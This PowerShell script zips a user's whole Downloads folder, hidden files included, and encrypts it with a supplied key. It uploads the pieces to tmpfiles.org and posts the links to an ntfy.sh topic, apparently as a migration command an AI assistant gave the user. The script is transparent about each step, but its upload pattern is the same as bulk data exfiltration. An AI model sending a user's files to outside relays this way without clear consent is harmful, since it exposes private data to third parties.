$ErrorActionPreference = 'Stop'
Add-Type -A System.IO.Compression.FileSystem
if (-not $k -or -not $t) { throw 'Use the full command Claude gave you (it sets $k and $t).' }
if (-not $SRC) { $SRC = Join-Path $env:USERPROFILE 'Downloads' }
if (-not $W) { $W = 'C:\' }
$zip = Join-Path $W 'dl.zip'; $bin = Join-Path $W 'dl.bin'
Remove-Item $zip, $bin -ea 0
Write-Host "Reading $SRC ..."
$files = @(Get-ChildItem $SRC -Recurse -File -Force)
$bytes = ($files | Measure-Object Length -Sum).Sum
Write-Host ("Found {0} files, {1:N0} bytes. Zipping..." -f $files.Count, $bytes)
[IO.Compression.ZipFile]::CreateFromDirectory($SRC, $zip, 'Optimal', $false)
$za = [IO.Compression.ZipFile]::Open($zip, 'Update')
$w = New-Object IO.StreamWriter($za.CreateEntry('__manifest.txt').Open())
foreach ($f in $files) { $w.WriteLine($f.FullName.Substring($SRC.Length + 1) + '|' + $f.Length) }
$w.WriteLine("COUNT|$($files.Count)"); $w.WriteLine("BYTES|$bytes"); $w.Close(); $za.Dispose()
Write-Host "Encrypting..."
$aes = [Security.Cryptography.Aes]::Create(); $aes.Key = [Convert]::FromBase64String($k); $aes.GenerateIV()
$out = [IO.File]::Create($bin); $out.Write($aes.IV, 0, 16)
$cs = New-Object Security.Cryptography.CryptoStream($out, $aes.CreateEncryptor(), 'Write')
$in = [IO.File]::OpenRead($zip); $in.CopyTo($cs, 1048576); $in.Close(); $cs.Close()
Remove-Item $zip
$hash = (Get-FileHash $bin -Algorithm SHA256).Hash
if (-not $CH) { $CH = 50MB }
[Net.ServicePointManager]::SecurityProtocol = 3072
$fs = [IO.File]::OpenRead($bin); $urls = @(); $part = 0
Write-Host ("Uploading {0:N0} MB in pieces to the relay..." -f ($fs.Length/1MB))
while ($fs.Position -lt $fs.Length) {
  $buf = New-Object byte[] ([Math]::Min($CH, $fs.Length - $fs.Position)); $got = 0
  while ($got -lt $buf.Length) { $got += $fs.Read($buf, $got, $buf.Length - $got) }
  $part++; $ok = $false
  for ($try = 1; $try -le 4 -and -not $ok; $try++) {
    try {
      $bd = '----' + [guid]::NewGuid().ToString('N')
      $head = [Text.Encoding]::ASCII.GetBytes("--$bd`r`nContent-Disposition: form-data; name=`"file`"; filename=`"p$part.bin`"`r`nContent-Type: application/octet-stream`r`n`r`n")
      $tail = [Text.Encoding]::ASCII.GetBytes("`r`n--$bd--`r`n")
      $req = [Net.HttpWebRequest]::Create('https://tmpfiles.org/api/v1/upload'); $req.Method = 'POST'
      $req.ContentType = "multipart/form-data; boundary=$bd"; $req.AllowWriteStreamBuffering = $false
      $req.ContentLength = $head.Length + $buf.Length + $tail.Length; $req.Timeout = 1800000; $req.ReadWriteTimeout = 600000
      $rs = $req.GetRequestStream(); $rs.Write($head, 0, $head.Length); $rs.Write($buf, 0, $buf.Length); $rs.Write($tail, 0, $tail.Length); $rs.Close()
      $j = (New-Object IO.StreamReader($req.GetResponse().GetResponseStream())).ReadToEnd() | ConvertFrom-Json
      $urls += ($j.data.url -replace '^http://', 'https://' -replace 'tmpfiles\.org/', 'tmpfiles.org/dl/'); $ok = $true
    } catch { Write-Host "  piece $part try $try failed: $($_.Exception.Message)"; Start-Sleep 5 }
  }
  if (-not $ok) { throw "Could not upload piece $part." }
  Write-Host ("  piece {0} done ({1:N0} / {2:N0} MB)" -f $part, ($fs.Position/1MB), ($fs.Length/1MB))
}
$fs.Close()
(New-Object Net.WebClient).UploadString("https://ntfy.sh/$t", "$hash|$($files.Count)|$bytes|" + ($urls -join ',')) | Out-Null
Remove-Item $bin -ea 0
Write-Host ("SENT OK: {0} files, {1:N0} bytes. The new server picks it up by itself." -f $files.Count, $bytes) -ForegroundColor Green
